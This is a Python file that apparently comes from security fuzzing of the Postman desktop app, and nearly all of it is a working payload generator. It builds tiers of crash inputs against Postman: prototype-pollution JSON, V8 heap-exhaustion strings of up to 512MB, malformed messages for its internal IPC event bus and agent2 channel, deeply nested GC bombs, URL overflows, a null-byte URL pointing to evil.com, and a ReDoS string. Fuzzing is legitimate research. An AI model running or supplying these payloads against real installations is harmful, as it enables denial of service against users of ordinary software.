"""
postman_crash_payloads.py
=========================
Focused crash payloads for Postman based on confirmed findings:

  - nodeIntegration=true, contextIsolation=false  (confirmed)
  - Renderer crash on PROTO_BASIC                 (confirmed)
  - IPC channels: PM_EB_INT_BROADCAST_MAIN, agent2 (confirmed)
  - Hang detected on PROTO_BASIC                  (confirmed)

Strategy:
  1. Prototype pollution variants  — amplify the confirmed crash
  2. V8 heap exhaustion            — OOM kill the renderer cleanly
  3. IPC event bus corruption      — malformed JSON to PM_EB_INT_BROADCAST_MAIN
  4. Agent2 channel attacks        — target the proxy/agent process
  5. Recursive structure bombs     — crash V8's garbage collector
"""

def get_payloads():
    payloads = []

    # ══════════════════════════════════════════════════════════════════
    # TIER 1 — CONFIRMED CRASH VECTOR: PROTOTYPE POLLUTION
    # PROTO_BASIC already caused renderer crash + hang.
    # These are amplified versions hitting same vector harder.
    # Expected: crash on most of these.
    # ══════════════════════════════════════════════════════════════════

    payloads += [
        {
            'id':   'PROTO_CRASH_1',
            'type': 'Prototype Pollution — toString override',
            'hint': 'renderer_crash',
            # Overriding toString breaks virtually every JS framework internally
            'data': '{"__proto__":{"toString":"FUZZ","valueOf":"FUZZ","constructor":"FUZZ"}}',
        },
        {
            'id':   'PROTO_CRASH_2',
            'type': 'Prototype Pollution — hasOwnProperty',
            'hint': 'renderer_crash',
            # Breaks all {}.hasOwnProperty() calls — very common in Postman internals
            'data': '{"__proto__":{"hasOwnProperty":null,"propertyIsEnumerable":null}}',
        },
        {
            'id':   'PROTO_CRASH_3',
            'type': 'Prototype Pollution — length override',
            'hint': 'renderer_crash',
            # Corrupts array length — triggers out-of-bounds in loops
            'data': '{"__proto__":{"length":-1,"push":null,"pop":null,"splice":null}}',
        },
        {
            'id':   'PROTO_CRASH_4',
            'type': 'Prototype Pollution — JSON methods',
            'hint': 'renderer_crash',
            # JSON.stringify uses toJSON — overriding crashes serialization
            'data': '{"__proto__":{"toJSON":null,"toLocaleString":null}}',
        },
        {
            'id':   'PROTO_CRASH_5',
            'type': 'Prototype Pollution — deep chain',
            'hint': 'renderer_crash',
            # Deep chain hits every object in the prototype hierarchy
            'data': (
                '{"__proto__":{"__proto__":{"__proto__":{"__proto__":{'
                '"polluted":true,"constructor":null,"toString":null}}}}}'
            ),
        },
        {
            'id':   'PROTO_CRASH_6',
            'type': 'Prototype Pollution — constructor chain',
            'hint': 'renderer_crash',
            'data': (
                '{"constructor":{"prototype":{"constructor":{"prototype":{'
                '"polluted":true,"toString":null}}}}}'
            ),
        },
        {
            'id':   'PROTO_REPEATED',
            'type': 'Prototype Pollution — mass object',
            'hint': 'renderer_crash',
            # Send the same pollution 1000 times in one payload
            'data': ('{"__proto__":{"polluted":true}},' * 1000)[:-1],
        },
    ]

    # ══════════════════════════════════════════════════════════════════
    # TIER 2 — V8 HEAP EXHAUSTION
    # nodeIntegration=true means no separate renderer memory cap.
    # 512MB will OOM-kill the renderer process cleanly and repeatably.
    # This is the most reliable crash — works on any Electron app.
    # ══════════════════════════════════════════════════════════════════

    payloads += [
        {
            'id':   'HEAP_64MB',
            'type': 'V8 Heap Exhaustion',
            'hint': 'renderer_crash',
            'data': 'A' * (64 * 1024 * 1024),
        },
        {
            'id':   'HEAP_256MB',
            'type': 'V8 Heap Exhaustion',
            'hint': 'renderer_crash',
            'data': 'A' * (256 * 1024 * 1024),
        },
        {
            'id':   'HEAP_512MB',
            'type': 'V8 Heap Exhaustion — near certain crash',
            'hint': 'renderer_crash_confirmed',
            'data': 'A' * (512 * 1024 * 1024),
        },
        {
            'id':   'HEAP_UNICODE_128MB',
            'type': 'V8 Heap Exhaustion Unicode',
            'hint': 'renderer_crash',
            # 2 bytes per char in V8 — more heap pressure per character count
            'data': '\u4e2d\u6587\u65e5\u672c\ud55c\uad6d' * (32 * 1024 * 1024 // 6),
        },
    ]

    # ══════════════════════════════════════════════════════════════════
    # TIER 3 — IPC EVENT BUS CORRUPTION
    # PM_EB_INT_BROADCAST_MAIN is Postman's internal event bus.
    # Confirmed to receive our payloads via ipc_monitor.
    # Malformed event structures crash the bus dispatcher.
    # ══════════════════════════════════════════════════════════════════

    payloads += [
        {
            'id':   'IPC_BUS_NULL_EVENT',
            'type': 'IPC Bus — null event type',
            'hint': 'ipc_crash',
            'data': '{"type":null,"payload":null,"channel":"PM_EB_INT_BROADCAST_MAIN"}',
        },
        {
            'id':   'IPC_BUS_UNDEFINED_HANDLER',
            'type': 'IPC Bus — undefined handler ref',
            'hint': 'ipc_crash',
            'data': '{"type":"UNDEFINED_EVENT_TYPE_FUZZ_9999","payload":{},"source":"renderer"}',
        },
        {
            'id':   'IPC_BUS_CIRCULAR',
            'type': 'IPC Bus — circular reference hint',
            'hint': 'ipc_crash',
            # JSON.stringify of circular refs crashes Node serialization
            'data': '{"a":{"b":{"c":{"d":{"e":{"f":{"g":{"__ref":"$"}}}}}}},"$":"root"}',
        },
        {
            'id':   'IPC_BUS_DEEP_JSON',
            'type': 'IPC Bus — deep JSON nesting',
            'hint': 'ipc_parser_crash',
            # Deep nesting crashes the structured clone algorithm used in IPC
            'data': '{"data":' + '{"nested":' * 5000 + '"value"' + '}' * 5000 + '}',
        },
        {
            'id':   'IPC_BUS_LARGE',
            'type': 'IPC Bus — large payload',
            'hint': 'ipc_memory',
            # IPC has a 256MB default message size limit in Electron
            # Sending near the limit crashes the IPC serializer
            'data': '{"type":"BROADCAST","payload":"' + 'X' * (64 * 1024 * 1024) + '"}',
        },
        {
            'id':   'IPC_AGENT2_POISON',
            'type': 'Agent2 Channel Poison',
            'hint': 'agent_crash',
            # agent2 is Postman's proxy/interceptor process
            # Malformed proxy config crashes the agent
            'data': '{"agent":"agent2","host":"127.0.0.1","port":-1,"protocol":null}',
        },
    ]

    # ══════════════════════════════════════════════════════════════════
    # TIER 4 — V8 GARBAGE COLLECTOR BOMBS
    # Create structures that are expensive for GC to collect.
    # Combined with large size = GC pause → hang → OOM crash.
    # ══════════════════════════════════════════════════════════════════

    payloads += [
        {
            'id':   'GC_ARRAY_BOMB',
            'type': 'GC Array Bomb',
            'hint': 'gc_hang_crash',
            # Deeply nested arrays — GC must walk entire structure to collect
            'data': '[' * 50000 + '1' + ']' * 50000,
        },
        {
            'id':   'GC_OBJECT_CHAIN',
            'type': 'GC Object Chain',
            'hint': 'gc_hang_crash',
            'data': ('{"a":' * 30000) + '"end"' + ('}' * 30000),
        },
        {
            'id':   'GC_STRING_CONCAT',
            'type': 'GC String Concat Bomb',
            'hint': 'gc_pressure',
            # Repeated unique strings — defeats V8 string interning
            'data': ''.join(f'uniquestring{i}:value{i},' for i in range(100000)),
        },
    ]

    # ══════════════════════════════════════════════════════════════════
    # TIER 5 — URL PARSER CRASHES
    # Postman's URL bar feeds into a URL parser before IPC.
    # Malformed URLs crash both the renderer parser and the agent.
    # ══════════════════════════════════════════════════════════════════

    payloads += [
        {
            'id':   'URL_OVERFLOW',
            'type': 'URL Buffer Overflow',
            'hint': 'url_parser_crash',
            'data': 'https://' + 'A' * (1024 * 1024) + '.com/' + 'B' * (1024 * 1024),
        },
        {
            'id':   'URL_AUTH_OVERFLOW',
            'type': 'URL Auth Overflow',
            'hint': 'url_parser_crash',
            'data': 'https://' + 'A' * 100000 + ':' + 'B' * 100000 + '@host.com',
        },
        {
            'id':   'URL_NULL_BYTE',
            'type': 'URL Null Byte Injection',
            'hint': 'url_parser_edge',
            'data': 'https://api.example.com\x00.evil.com/path',
        },
        {
            'id':   'URL_SCHEME_OVERFLOW',
            'type': 'URL Scheme Overflow',
            'hint': 'url_parser_crash',
            'data': 'A' * 100000 + '://host.com',
        },
        {
            'id':   'URL_UNICODE_HOST',
            'type': 'URL Unicode Host IDN crash',
            'hint': 'url_parser_crash',
            # IDN encoding of surrogates crashes some URL parsers
            'data': 'https://\ud800\udfff\ud800\udfff.com/' + 'A' * 10000,
        },
        {
            'id':   'URL_REDOS',
            'type': 'URL ReDoS',
            'hint': 'cpu_hang',
            # Catastrophic backtracking in URL validation regex
            'data': 'http://' + 'a@' * 10000 + 'b',
        },
    ]

    # Remove any entries with syntax errors from GC_ARRAY_BOMB above
    payloads = [p for p in payloads if 'data' in p and isinstance(p.get('data'), str)]

    return payloads
